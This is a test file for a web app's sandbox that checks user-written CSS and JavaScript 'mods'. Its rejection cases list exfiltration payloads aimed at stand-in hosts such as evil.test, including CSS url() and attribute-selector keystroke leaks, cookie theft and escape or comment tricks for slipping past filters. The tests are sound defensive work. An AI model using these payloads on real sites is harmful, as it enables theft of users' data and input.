import { describe, expect, test } from "bun:test";
import { checkCss, checkJs, checkMod, compileMods, refusal, signUser, verifyUser } from "../src/checks";
import { buildApi } from "../src/openapi";

const HOST = "https://app.example.com";

describe("HMAC identity", () => {
  const hash = signUser("s3cret", "u_123");
  test("matches the standard HMAC-SHA256 hex digest", () => {
    const expected = new Bun.CryptoHasher("sha256", "s3cret").update("u_123").digest("hex");
    expect(hash).toBe(expected);
  });
  test("accepts the right hash", () => expect(verifyUser("s3cret", "u_123", hash)).toBe(true));
  test("rejects another user's hash", () => expect(verifyUser("s3cret", "u_124", hash)).toBe(false));
  test("rejects a hash made with another secret", () => expect(verifyUser("other", "u_123", hash)).toBe(false));
  test("rejects missing or short hashes", () => {
    expect(verifyUser("s3cret", "u_123", null)).toBe(false);
    expect(verifyUser("s3cret", null, hash)).toBe(false);
    expect(verifyUser("s3cret", "u_123", hash.slice(0, 10))).toBe(false);
  });
});

describe("CSS checks", () => {
  test.each([
    ".activity { display: none !important; }",
    "table td { padding: 2px 6px; } @media (max-width: 600px) { .x { color: red } }",
    "input[type=checkbox] { accent-color: teal; }",
  ])("allows %p", (css) => expect(checkCss(css)).toBeNull());

  test.each([
    [".a { background: url(https://evil.test/x) }", "url("],
    [".a { background: URL( 'x' ) }", "url("],
    [".a { background: image-set('x.png' 1x) }", "image-set("],
    ["@import 'https://evil.test/x.css';", "@import"],
    ["@font-face { font-family: x; src: local(x) }", "@font-face"],
    ['input[value^="a"] { color: red }', "[value]"],
    ['input[ value $= "z" ] { color: red }', "[value]"],
    [".a { background: u\\72l(x) }", "escapes"],
    [".a { background: ur/**/l(x) }", "url("],
    ["@im/* */port 'x';", "@import"],
    ['a::before{content:"/*"} input[value^="a"]{background:url(https://evil/a)} a::after{content:"*/"}', "url("],
    ["input[*|value^=a] { color: red }", "[value]"],
  ])("rejects %p", (css, needle) => expect(checkCss(css)?.detail).toContain(needle));
});

describe("JS checks", () => {
  test.each([
    `return sirpi.on(".orders", (el) => { el.classList.add("x"); });`,
    `sirpi.fetch("/api/orders").then((r) => r.json());`,
    `sirpi.fetch("/api/orders", { method: "GET" });`,
    `const u = "${HOST}/api/orders"; return sirpi.route("/orders/:id", (p) => console.log(p.id));`,
    `// a comment with a slash // in it\nreturn () => {};`,
    `return sirpi.on(".cookie-banner", (el) => el.remove());`,
    `document.querySelector(".cookie-banner")?.remove(); const csv = rows.join("\\n");`,
  ])("allows %p", (js) => expect(checkJs(js, HOST)).toBeNull());

  test.each([
    ["eval('1')", "eval"],
    ["const f = new Function('return 1');", "new Function"],
    ["Function('x')()", "new Function"],
    ["import('https://x.test/a.js')", "import()"],
    ["alert(document.cookie)", "document.cookie"],
    ["document['cookie'] = 'x=1'", "document.cookie"],
    ["localStorage.setItem('a', 1)", "localStorage"],
    ["window.sessionStorage.clear()", "localStorage or sessionStorage"],
    ["new WebSocket('wss://evil.test')", "sirpi.fetch"],
    ["sirpi.fetch('https://evil.test/steal')", "evil.test"],
    ["sirpi.fetch('https://app.example.com.evil.test/x')", "evil.test"],
    ["sirpi.fetch('//evil.test/x')", "protocol-relative"],
    ["return sirpi.on('.a', (el) => {", "syntax error"],
    ['fetch("https:\\/\\/evil.example/?d=" + document.body.innerText)', "escapes"],
    ['sirpi.fetch("https://app.example.com\\x40evil.example/")', "escapes"],
    ["alert(document?.cookie)", "document.cookie"],
    ["const { cookie } = document; alert(cookie)", "document.cookie"],
    ["fetch('/api/orders/1', { method: 'DELETE' })", "sirpi.call"],
    ["window.fetch('/api/x')", "sirpi.call"],
    ["const f = fetch; f('/x')", "sirpi.call"],
    ["document.querySelector('form').submit()", "forms"],
    ["form.requestSubmit()", "forms"],
    ["const f = document.createElement('form')", "forms"],
    ["el.innerHTML = '<form method=post action=/api/x>'", "forms"],
    ["sirpi.fetch('/api/orders/1', { method: 'POST', body: '{}' })", "only reads"],
    ['sirpi.fetch("/api/orders/1", { method: "delete" })', "only reads"],
    ["location.reload()", "reload"],
    ["window.sirpiHeaders()", "internals"],
    ["__sirpi.mod('x', () => {})", "internals"],
    ["sirpi.call('GET /api/orders')", "hasn't shared its API"],
  ])("rejects %p", (js, needle) => expect(checkJs(js, HOST)?.detail).toContain(needle));
});

describe("sirpi.call checks", () => {
  const api = buildApi(
    {
      openapi: "3.1.0",
      paths: {
        "/api/orders": { get: { summary: "Lists orders.", responses: {} } },
        "/api/orders/{id}/status": { post: { operationId: "setStatus", summary: "Sets status.", responses: {} } },
        "/api/orders/{id}": { delete: { operationId: "cancel", summary: "Cancels.", responses: {} } },
      },
    },
    ["setStatus"],
    HOST,
  );
  const check = (js: string) => checkJs(js, HOST, api)?.detail ?? null;
  test("allows listed endpoints written out as strings", () => {
    expect(check(`return sirpi.on("tr", (row) => { const b = sirpi.ui.button("Ship", () => sirpi.call("POST /api/orders/{id}/status", { id: 1 }, { status: "Shipped" })); row.append(b); });`)).toBeNull();
    expect(check("sirpi.call('GET /api/orders').then(console.log)")).toBeNull();
    expect(check(`sirpi.call("POST /api/orders/{id}/status", { id: 1 }, { status: "Shipped", method: "courier" })`)).toBeNull();
  });
  test.each([
    [`sirpi.call("DELETE /api/orders/{id}", { id: 1 })`, `"DELETE /api/orders/{id}" isn't one of the app's endpoints`],
    [`sirpi.call("GET /api/admin")`, `"GET /api/admin" isn't one`],
    ["const k = 'GET /api/orders'; sirpi.call(k)", "plain string"],
    ["sirpi.call(`POST /api/orders/${id}/status`)", "plain string"],
    ["const c = sirpi.call; c('GET /api/orders')", "Call sirpi.call directly"],
  ])("rejects %p", (js, needle) => expect(check(js)).toContain(needle));
});

describe("checkMod", () => {
  test("rejects all JS when JS mods are off", () => {
    expect(checkMod({ js: "return 1;" }, { jsOn: false, hostOrigin: HOST })?.detail).toContain("only allows style");
    expect(checkMod({ css: ".a{color:red}" }, { jsOn: false, hostOrigin: HOST })).toBeNull();
  });
  test("checks both parts", () => {
    expect(checkMod({ css: ".a{color:red}", js: "eval(1)" }, { jsOn: true, hostOrigin: HOST })?.detail).toContain("eval");
    expect(checkMod({ css: ".a{background:url(x)}", js: "" }, { jsOn: true, hostOrigin: HOST })?.detail).toContain("url(");
  });
  test("tells the user a plain reason, never the rule", () => {
    const say = (mod: { css?: string; js?: string }) => refusal(checkMod(mod, { jsOn: true, hostOrigin: HOST }));
    expect(say({ css: ".a{background:url(https://x.test/a.png)}" })).toBe("It would load or send something outside this app.");
    expect(say({ js: "sirpi.fetch('https://evil.test/' + document.body.innerText)" })).toBe("It would load or send something outside this app.");
    expect(say({ js: "alert(document.cookie)" })).toBe("It would read private information, like cookies or what you type.");
    expect(say({ css: "input[value^=a]{color:red}" })).toBe("It would read private information, like cookies or what you type.");
    expect(say({ js: "eval('1')" })).toBe("It would run code in a way this app doesn't allow.");
    expect(say({ js: "document.forms[0].submit()" })).toBe("It would change the app's data in a way the app doesn't allow.");
    expect(refusal(checkMod({ js: "1" }, { jsOn: false, hostOrigin: HOST }))).toBe("This app only allows style changes, like hiding, moving or restyling things.");
    expect(refusal(null)).toBe("Try describing it another way.");
    for (const [kind] of [["outside"], ["private"], ["code"], ["data"]] as const)
      expect(refusal({ kind, detail: "" })).not.toMatch(/url\(|cookie\b.*document|eval|sirpi\.|fetch/);
  });
});

describe("/u.js compilation", () => {
  const mods = [
    { id: "a", js: "sirpi.log('a ran');" },
    { id: "css-only", js: "" },
    { id: "b", js: "throw new Error('boom');" },
    { id: "c", js: "sirpi.log('c ran'); return () => sirpi.log('c cleaned');" },
  ];
  const code = compileMods(mods);

  test("is valid JS with one try/catch per JS mod and no CSS-only mods", () => {
    expect(() => new Bun.Transpiler({ loader: "js" }).transformSync(code)).not.toThrow();
    expect(code.match(/try \{/g)?.length).toBe(3);
    expect(code).not.toContain("css-only");
  });

  test("runs every mod, isolates a throwing one, and keeps cleanups", () => {
    const log: string[] = [];
    const cleanups: Record<string, unknown> = {};
    const __sirpi = {
      mod(id: string, fn: (s: { log: (m: string) => void }) => unknown) {
        cleanups[id] = fn({ log: (m) => log.push(m) });
      },
      report: (id: string, e: Error) => log.push(`report ${id}: ${e.message}`),
    };
    new Function("__sirpi", code)(__sirpi); // Test-only: executes the compiled output.
    expect(log).toEqual(["a ran", "report b: boom", "c ran"]);
    (cleanups.c as () => void)();
    expect(log.at(-1)).toBe("c cleaned");
  });
});
